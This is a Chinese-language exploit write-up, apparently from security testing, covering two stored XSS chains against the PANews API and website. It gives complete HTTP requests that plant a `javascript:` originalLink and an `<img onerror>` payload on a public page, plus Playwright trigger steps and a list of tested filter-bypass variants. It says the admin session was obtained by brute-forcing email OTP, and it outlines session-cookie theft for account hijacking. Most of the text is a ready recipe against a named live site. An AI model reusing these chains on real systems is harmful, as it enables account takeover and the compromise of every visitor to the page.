# PANews universal-api → www SSR 存储型 XSS（originalLink / hooks 文案）

同一根因：universal-api 侧不可信输入未做 HTML 实体编码 / URL 协议白名单，www.panewslab.com 的 SSR 模板把它原样写进 `text/html`，且全站响应**无 Content-Security-Policy**，
所以 `javascript:` href 可点击执行、`<img onerror>` 可零交互自动执行。会话头 `PA-User-Session` **非 HttpOnly**，脚本可直接读 `document.cookie` / 或前端存储的会话并外带。

## 前置条件

1. 一个**可写**的 `PA-User-Session`：
   - 管理员/super-admin：可发布文章、可签发 preview-token（本链由 email OTP 在线穷举接管取得，见同靶标 OTP 条目）；
   - 普通可写账号：可 PATCH hooks 文案。
2. 一个 APPROVED 的 columnId（`POST /articles` 要求 `relations.columns` 至少 1 项）。
3. 未发布文章要让 www 渲染，需管理员签发 preview-token；文章转 PUBLISHED 后无需 token 即公开可触发。
4. 操作机：`curl --noproxy '*'` 直连（有系统代理会拿到假 200/边缘页）；触发判定需真实浏览器（Playwright/Chromium），curl 只能证明 SSR 输出未转义，不能证明执行。

## 链 A：originalLink 接受 javascript: 伪协议（点击执行）

```http
### 1) 建 DRAFT 文章
POST /articles HTTP/1.1
Host: universal-api.panewslab.com
PA-User-Session: <PA-User-Session>
Content-Type: application/json

{"lang":{"source":"zh"},"data":{"title":"probe-<NONCE>","desc":"tmp","content":"<NONCE>"},"relations":{"columns":["<APPROVED_COLUMN_ID>"]}}
# → 201 {"id":"<ARTICLE_ID>","status":"DRAFT"}

### 2) 写入伪协议（无协议白名单 / 无净化）
PATCH /articles/<ARTICLE_ID> HTTP/1.1
Host: universal-api.panewslab.com
PA-User-Session: <PA-User-Session>
Content-Type: application/json

{"data":{"originalLink":"javascript:void(document.title='PWN')"}}
# → 200；随后 GET 读回 originalLink 原样保留

### 3) 管理员签发 preview token（让 www 渲染未发布文章）
PUT /articles/<ARTICLE_ID>/preview HTTP/1.1
Host: universal-api.panewslab.com
PA-User-Session: <PA-User-Session>
Content-Type: application/json

{"expiresAt":"<ISO8601 未来时间>"}
# → 201 {"token":"<PREVIEW_TOKEN>","expiresAt":"..."}

### 4) www 渲染：originalLink 原样绑定为原生 <a href>，无 CSP
GET /zh/articles/<ARTICLE_ID>?preview-token=<PREVIEW_TOKEN> HTTP/1.1
Host: www.panewslab.com
# → 200，SSR 片段：
#   <a href="javascript:void(document.title=&#39;PWN&#39;)" class="text-brand-primary ...">原文链接</a>
# 响应头：无 content-security-policy

### 5) 真实浏览器点击即执行
# Playwright headless Chromium:
#   page.goto(preview_url)
#   locator("a[href^='javascript:']").click()
# 判据：document.title 变为 PWN，location 未跳转，console 无异常
```

## 链 B：hooks 页面文案未编码（自动执行，公开页零交互）

```http
### 1) 写入含 HTML 的文案
PATCH /hooks/<HOOK_ID>/targets/zh HTTP/1.1
Host: universal-api.panewslab.com
PA-User-Session: <PA-User-Session>
Content-Type: application/json

{ "...": "<原有字段>", "text": "<原值> PA29348-NONCE <img src=x onerror=\"document.title='PWN'\">" }
# → 200，响应回显已存文本

### 2) 公开页 SSR 原样输出未转义标签
GET https://www.panewslab.com/zh/about?cb=<NONCE> HTTP/1.1
Host: www.panewslab.com
# → 200；正文含：<p>PA29348-NONCE <img src=x onerror="document.title='PWN'"> ...</p>

### 3) 任何访客打开即自动执行
# Playwright headless Chromium: page.goto("https://www.panewslab.com/zh/about")
# 判据：TITLE 被改写为 PWN（onerror 触发）
```

## 失败时的常见原因 / 阴性对照（已实测）

- **正文 `content` 字段不能打**（写侧有净化，别白费时间）：同一文章上实测
  - `[link](javascript:…)` → `\[link]\(javascript:…)`
  - `<a href="javascript:…">` → `<a href="">`
  - `<img onerror>` → `<img src="x" alt="">`（属性被剥）
  - `<svg>` / `<details>` 标签被剥
  - `JaVaScRiPt:` / `&#106;avascript:` / `javascript&colon;` / 含 tab / 前导空格 等 href 变体全部清空
  → 因此走 `originalLink`（不做协议校验）与 `hooks` 文案（不做实体编码）两个点。
- 401/403：会话无效或账号无写权限。
- `/zh/about` 不出现文本：hookId/locale 取错，先枚举 `GET /hooks` 或从前端取对照。
- preview URL 404：token 过期。
- curl 看到 `href="javascript:…"` 却判不出执行：真浏览器点击才执行，必须用 Playwright/Chromium。

## 影响与升级

- 链 B 是公开页面、零交互：所有访问 `/zh/about` 的登录用户都会执行攻击者 JS。
- `PA-User-Session` 非 HttpOnly → 脚本读取后可外带，直接劫持账号；也可篡改页面做水坑/供应链投毒（加载第三方脚本、改跳转）。
- 无 CSP 使内联事件处理器与 javascript: URI 均可执行。

## 回滚 / 清理

```http
# hooks：把 text 字段 PATCH 回原值，回读 len/sha256 一致，再取 /zh/about marker 计数 0、title 恢复「关于我们 | PANews」
PATCH /hooks/<HOOK_ID>/targets/zh   (原值)

# 文章：删除临时文章
DELETE /articles/<ARTICLE_ID>        → 204
GET    /articles/<ARTICLE_ID>        → 404 Article not found
```
